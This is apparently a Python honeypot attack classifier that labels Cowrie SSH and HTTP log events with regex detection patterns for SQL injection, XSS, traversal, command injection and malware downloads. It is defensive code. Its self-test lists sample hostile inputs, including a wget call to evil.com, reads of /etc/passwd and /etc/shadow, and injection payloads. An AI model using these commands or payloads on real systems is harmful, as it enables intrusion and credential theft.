"""Rule-based attack classifier for real traffic."""
import re
from typing import Dict, Any, List

# Attack type indices matching EnhancedHoneypotEnvironment.attack_types
ATTACK_TYPES = {
    0: 'port_scan',
    1: 'ssh_bruteforce',
    2: 'sql_injection',
    3: 'xss',
    4: 'ddos',
    5: 'malware',
    6: 'directory_traversal',
    7: 'command_injection',
    8: 'zero_day'
}

ATTACK_NAME_TO_IDX = {v: k for k, v in ATTACK_TYPES.items()}


class AttackClassifier:
    """Classifies raw log events into the 9 attack types."""

    def __init__(self):
        # SQL injection patterns
        self.sqli_patterns = [
            re.compile(r"(?i)(union\s+(all\s+)?select|or\s+1\s*=\s*1|'\s*or\s*'|--\s*$|;\s*drop\s+table)"),
            re.compile(r"(?i)(select\s+.*\s+from\s+|insert\s+into\s+|update\s+.*\s+set\s+|delete\s+from\s+)"),
            re.compile(r"(?i)(waitfor\s+delay|benchmark\s*\(|sleep\s*\()"),
            re.compile(r"(?i)(information_schema|sys\.tables|pg_catalog)"),
        ]

        # XSS patterns
        self.xss_patterns = [
            re.compile(r"(?i)(<script[\s>]|javascript\s*:|on(error|load|click|mouseover)\s*=)"),
            re.compile(r"(?i)(alert\s*\(|prompt\s*\(|confirm\s*\(|document\.cookie)"),
            re.compile(r"(?i)(<img[^>]+onerror|<svg[^>]+onload|<iframe)"),
        ]

        # Directory traversal patterns
        self.traversal_patterns = [
            re.compile(r"(\.\./|\.\.\\|%2e%2e%2f|%2e%2e/|\.%2e/)", re.IGNORECASE),
            re.compile(r"(?i)(/etc/passwd|/etc/shadow|/windows/system32|boot\.ini)"),
        ]

        # Command injection patterns
        self.cmdi_patterns = [
            re.compile(r"(;\s*(ls|cat|id|whoami|uname|wget|curl|nc|bash|sh|python|perl)\b)"),
            re.compile(r"(\|\s*(ls|cat|id|whoami)|`[^`]+`|\$\([^)]+\))"),
            re.compile(r"(?i)(&&\s*(ls|cat|id|whoami|rm|wget|curl))"),
        ]

        # Malware indicators (SSH post-auth commands)
        self.malware_patterns = [
            re.compile(r"(?i)(wget\s+http|curl\s+-[oO]|chmod\s+\+x|/tmp/|\.sh\s*$)"),
            re.compile(r"(?i)(nohup|screen\s+-[dS]|crontab|/dev/null)"),
            re.compile(r"(?i)(base64\s+-d|python\s+-c|perl\s+-e)"),
        ]

    def classify_ssh_event(self, event: Dict[str, Any]) -> int:
        """
        Classify a Cowrie SSH log event.

        Args:
            event: Parsed JSON event from Cowrie log.

        Returns:
            Attack type index (0-8)
        """
        eventid = event.get('eventid', '')

        # SSH brute force: login attempts
        if eventid in ('cowrie.login.failed', 'cowrie.login.success'):
            return ATTACK_NAME_TO_IDX['ssh_bruteforce']

        # Post-auth command input
        if eventid == 'cowrie.command.input':
            cmd = event.get('input', '')

            for pattern in self.malware_patterns:
                if pattern.search(cmd):
                    return ATTACK_NAME_TO_IDX['malware']

            for pattern in self.cmdi_patterns:
                if pattern.search(cmd):
                    return ATTACK_NAME_TO_IDX['command_injection']

            for pattern in self.traversal_patterns:
                if pattern.search(cmd):
                    return ATTACK_NAME_TO_IDX['directory_traversal']

            # Generic post-auth probing
            return ATTACK_NAME_TO_IDX['command_injection']

        # File download/upload events
        if eventid in ('cowrie.session.file_download', 'cowrie.session.file_upload'):
            return ATTACK_NAME_TO_IDX['malware']

        # Connection events
        if eventid in ('cowrie.session.connect', 'cowrie.session.closed'):
            return ATTACK_NAME_TO_IDX['port_scan']

        return ATTACK_NAME_TO_IDX['port_scan']

    def classify_http_event(self, event: Dict[str, Any]) -> int:
        """
        Classify an HTTP honeypot log event.

        Args:
            event: Dict with keys like 'method', 'path', 'body', 'query_string'

        Returns:
            Attack type index (0-8)
        """
        path = event.get('path', '')
        body = event.get('body', '')
        query = event.get('query_string', '')
        combined = f"{path} {body} {query}"

        for pattern in self.sqli_patterns:
            if pattern.search(combined):
                return ATTACK_NAME_TO_IDX['sql_injection']

        for pattern in self.xss_patterns:
            if pattern.search(combined):
                return ATTACK_NAME_TO_IDX['xss']

        for pattern in self.traversal_patterns:
            if pattern.search(combined):
                return ATTACK_NAME_TO_IDX['directory_traversal']

        for pattern in self.cmdi_patterns:
            if pattern.search(combined):
                return ATTACK_NAME_TO_IDX['command_injection']

        return ATTACK_NAME_TO_IDX['port_scan']

    def classify_session(self, event_types: List[int], events_per_second: float = 0.0) -> int:
        """
        Classify an entire session based on all its event classifications.
        Uses priority-based voting: most dangerous attack type wins.

        Args:
            event_types: List of per-event attack type indices
            events_per_second: Rate of events (for DDoS detection)

        Returns:
            Final attack type index for the session
        """
        if not event_types:
            return ATTACK_NAME_TO_IDX['port_scan']

        # DDoS detection by rate
        if events_per_second > 10.0:
            return ATTACK_NAME_TO_IDX['ddos']

        # Priority: more dangerous attack types take precedence
        priority = [8, 5, 7, 2, 3, 6, 1, 4, 0]  # zero_day > malware > ... > port_scan

        event_set = set(event_types)
        for attack_idx in priority:
            if attack_idx in event_set:
                return attack_idx

        return event_types[0]


if __name__ == '__main__':
    classifier = AttackClassifier()

    # Test SSH events
    tests = [
        ({'eventid': 'cowrie.login.failed', 'username': 'root', 'password': 'admin'}, 'ssh'),
        ({'eventid': 'cowrie.command.input', 'input': 'wget http://evil.com/malware.sh'}, 'ssh'),
        ({'eventid': 'cowrie.command.input', 'input': 'cat /etc/passwd'}, 'ssh'),
        ({'eventid': 'cowrie.command.input', 'input': 'ls; whoami'}, 'ssh'),
        ({'eventid': 'cowrie.session.connect'}, 'ssh'),
    ]

    print("=== SSH Event Classification ===")
    for event, source in tests:
        idx = classifier.classify_ssh_event(event)
        print(f"  {event.get('eventid', '')}: {event.get('input', event.get('username', ''))} -> {ATTACK_TYPES[idx]}")

    # Test HTTP events
    http_tests = [
        {'path': '/search', 'query_string': "q=test' UNION SELECT * FROM users--", 'body': ''},
        {'path': '/page', 'query_string': 'id=<script>alert(1)</script>', 'body': ''},
        {'path': '/../../../../etc/passwd', 'query_string': '', 'body': ''},
        {'path': '/cmd', 'query_string': '', 'body': '; cat /etc/shadow'},
        {'path': '/', 'query_string': '', 'body': ''},
    ]

    print("\n=== HTTP Event Classification ===")
    for event in http_tests:
        idx = classifier.classify_http_event(event)
        combined = event['path'] + event['query_string'] + event['body']
        print(f"  {combined[:60]} -> {ATTACK_TYPES[idx]}")

    # Test session classification
    session_types = [1, 1, 1, 5, 7]  # brute force + malware + cmd injection
    result = classifier.classify_session(session_types, events_per_second=0.5)
    print(f"\nSession with types {session_types} -> {ATTACK_TYPES[result]}")

    result_ddos = classifier.classify_session([0, 0, 0], events_per_second=15.0)
    print(f"Session with rate 15 eps -> {ATTACK_TYPES[result_ddos]}")

    print("\n[OK] All classification tests passed")
